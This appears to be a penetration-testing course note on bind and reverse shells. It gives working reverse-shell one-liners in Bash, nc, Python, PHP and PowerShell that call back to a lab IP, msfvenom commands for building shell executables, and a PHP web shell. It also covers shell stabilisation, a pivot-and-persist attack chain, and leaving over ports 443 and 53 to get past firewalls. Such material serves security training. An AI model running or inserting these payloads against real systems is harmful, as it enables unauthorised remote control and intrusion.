---
title: "Shells and Reverse Shells"
theme: "Access"
level: "Intermediate"
language: en
related_rooms:
  - "Shells Overview"
tags: [shell, reverse-shell, bind-shell, netcat, payload, web-shell, pivoting, access]
updated: 2026-09-20
---

# Shells and Reverse Shells

> **In one sentence.** Finding a vulnerability is good; **getting a shell** is the goal. The
> *shell* is command-line access to the target machine — the moment you go from "I see a
> flaw" to "I control the machine". The whole art is getting that shell **despite** the
> firewall, then making it stable and stealthy.

**Guiding analogy.** Exploiting a flaw is picking the lock. The shell is stepping through the
door and finding yourself *inside*, hand on the switches. A **bind shell** is leaving a door
unlocked and pushing it open from outside; a **reverse shell** is convincing the house to
come **fetch you** — far more effective, because firewalls watch who comes in, rarely who
goes out.

---

## 1. What a shell is

A **shell** interprets the commands you type and has the system run them: `bash`, `sh`, `zsh`
on Linux; `cmd.exe`, `powershell.exe` on Windows (chapters 01 and 05). In offensive security,
"getting a shell" means getting **remote access** to that shell on the target.

Two main families, by **who initiates the connection**:

| | Bind shell | Reverse shell |
|---|---|---|
| Who listens? | The **target** opens a port and waits | The **attacker** listens |
| Who connects? | The attacker to the target | The **target** to the attacker |
| Crosses the target's inbound firewall? | **No** (usually blocked) | **Yes** (it is outbound traffic) |
| When to use? | Rare (target directly reachable) | **The standard** |

> **Why the reverse shell dominates.** Firewalls tightly filter **inbound** traffic (nobody
> should open a door inward) but generously allow **outbound** traffic (machines need web
> access). A reverse shell exploits exactly this imbalance: it is the target "calling out",
> innocuous behaviour to the firewall. **You do not force the front door: you make the house
> ring you at home.**

---

## 2. The listener — netcat, the base tool

Before receiving a reverse shell, the attacker sets up a **listener**. The canonical tool is
**netcat** (`nc`), the "network swiss army knife".

```bash
# ATTACKER side: listen on port 4444
nc -lvnp 4444
#   -l = listen   -v = verbose   -n = no DNS   -p = port

# TARGET side: connect back to the attacker, handing over a shell
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1     # pure Bash reverse shell (no tool)
nc 10.10.14.7 4444 -e /bin/bash              # if nc supports -e
```

The Bash reverse shell `bash -i >& /dev/tcp/IP/PORT 0>&1` is worth understanding: it opens a
TCP connection to the attacker via Bash's `/dev/tcp` pseudo-file, and **redirects** the
shell's input and output there (chapter 01's redirections). No tool to install — it lives off
the land (LOTL).

> **Alternatives to netcat.** `ncat` (encrypted, `--ssl`), `socat` (far more robust, gives a
> stable and encrypted shell), `rlwrap` (adds history and line editing). On a real target, an
> encrypted **socat shell** evades the network inspection a cleartext netcat would suffer.

---

## 3. Payloads by target

The **payload** is the piece of code that, run on the target, opens the reverse shell. You
adapt it to what is available on the machine:

```bash
# Bash
bash -i >& /dev/tcp/10.10.14.7/4444 0>&1

# Python (often present)
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("10.10.14.7",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'

# PHP (on a web server)
php -r '$s=fsockopen("10.10.14.7",4444);exec("/bin/bash -i <&3 >&3 2>&3");'

# PowerShell (Windows) — see chapter 05
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.10.14.7',4444);..."
```

> **The multi-language reflex.** You do not always know what is installed on the target. The
> reflex is to keep a payload per language (Bash, Python, PHP, Perl, PowerShell, `nc`) and try
> the one matching what the machine offers. The site **revshells.com** generates these
> payloads on demand — a must-have.

**Msfvenom** (from Metasploit, see the Metasploit note) generates more elaborate payloads,
including standalone executables:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=4444 -f elf -o shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=4444 -f exe -o s.exe
```

---

## 4. The web shell

A **web shell** is a payload dropped on a **web server** (via an upload flaw, an injection…)
that runs commands passed in the URL. The most minimal, in PHP:

```php
<?php system($_GET['cmd']); ?>
```

Dropped as `shell.php`, you call it: `http://target/shell.php?cmd=whoami`. The server runs the
command with the web service's rights (often `www-data`) and returns the result in the page.

> **Think like an operator — from web shell to reverse shell.** A web shell is handy but
> **fragile** (not interactive, limited, visible in the web logs). The first move after
> getting one: use it to launch a proper **reverse shell** (`?cmd=bash+-i+>%26...`), to move
> to interactive, stable access. The web shell is the foot in the door; the reverse shell is
> settling into the living room. Fuller web shells exist (`p0wny-shell`, `weevely`), but each
> is a backdoor a defender spots by reading the server's files.

---

## 5. Stabilising a shell

A raw reverse shell is uncomfortable and unstable: no auto-completion, no history, `Ctrl+C`
kills the session, no interactive editor. You **stabilise** it immediately:

```bash
# 1. Get a real TTY via Python
python3 -c 'import pty; pty.spawn("/bin/bash")'
# 2. Hand control to the remote shell
export TERM=xterm
# 3. Ctrl+Z to suspend, then on the attacker side:
stty raw -echo; fg
# → fully interactive shell (arrows, Ctrl+C, tab, vim…)
```

> **Why stabilise first.** An unstable shell where `Ctrl+C` disconnects you and where `sudo`
> or `ssh` fail (no TTY) loses your access at the first misstep. Stabilisation is the **very
> first move** after receiving the shell, before even enumeration. It is what separates access
> that holds from access you stupidly lose.

---

## 6. Think like an operator — the full chain

```
1. EXPLOIT       A flaw lets you run a command on the target
2. TRIGGER       That command launches a reverse-shell payload
3. RECEIVE       The listener (nc -lvnp 4444) catches the outbound connection
4. STABILISE     pty + stty raw -echo → interactive shell
5. ENUMERATE     whoami, id, sudo -l (chapters 02-03)
6. ESCALATE      To root/SYSTEM (chapter 03 / 04)
7. PIVOT         SSH -D / chisel → reach the internal network (chapter 07)
8. PERSIST       SSH key, service, task (chapters 02-04)
```

> **The through-line.** The shell is the **hinge** of the whole engagement: before it, you
> look for a door; after it, you are inside and the rest of the grimoire applies (enumeration,
> escalation, lateral movement, persistence). Choosing reverse over bind, encrypted over
> cleartext, stable over raw is not cosmetic: it is the difference between access that
> survives and access you lose.

---

## 7. Disobey

- **You are told "the firewall blocks inbound connections".** Perfect: you do not come in,
  you make the target **go out** (reverse shell). The rule only covered one direction.
- **You are told "outbound traffic is filtered too".** You leave over an **allowed** port:
  443 (HTTPS) or 53 (DNS) almost always pass. A reverse shell on port 443 looks like mundane
  outbound web.
- **You are told "no tools are installed, no netcat".** Bash itself (`/dev/tcp/...`), Python,
  PHP, Perl carry a reverse shell with nothing installed. Living off the land (LOTL): the
  machine already provides everything.
- **You are told "this web shell is just a small command execution".** Enough to launch a
  full reverse shell, then escalation, then persistence. The small hole is the start of the
  big breach.

> **Principle.** A firewall embodies a directional assumption: "danger comes from outside,
> filter the entrance". The operator reverses the direction — it is the machine that calls.
> Every perimeter defence assumes a direction of flow; the reverse shell is living proof you
> can always choose the other one. You do not fight the rule, you go around it by its
> geometry.

---

## Key takeaways

1. **The shell is the goal**: the move from "I see a flaw" to "I control the machine".
2. **Reverse > bind**: outbound traffic crosses the firewall, inbound does not.
3. **`nc -lvnp 4444`** on the attacker side; a reverse-shell payload on the target.
4. **A payload per language** (Bash, Python, PHP, PowerShell) or revshells.com / msfvenom.
5. **Web shell** = foot in the door → use it for a clean reverse shell.
6. **Stabilise first** (`pty` + `stty raw -echo`) before anything else.
7. **Leave over 443/53** when outbound traffic is filtered.

---

## See also

- [[01-linux-command-line]] — redirections (`>&`, `0>&1`) at the heart of the reverse shell
- [[03-linux-privilege-escalation]] — what to do once the shell is obtained
- [[05-windows-powershell]] — PowerShell reverse shells, AMSI evasion
- [[07-networking-secure-protocols]] — pivoting with SSH once inside
- [[19-web-burp-suite]] and [[20-web-enumeration]] — getting the initial execution
- Room note: [[../rooms/shells-overview]]
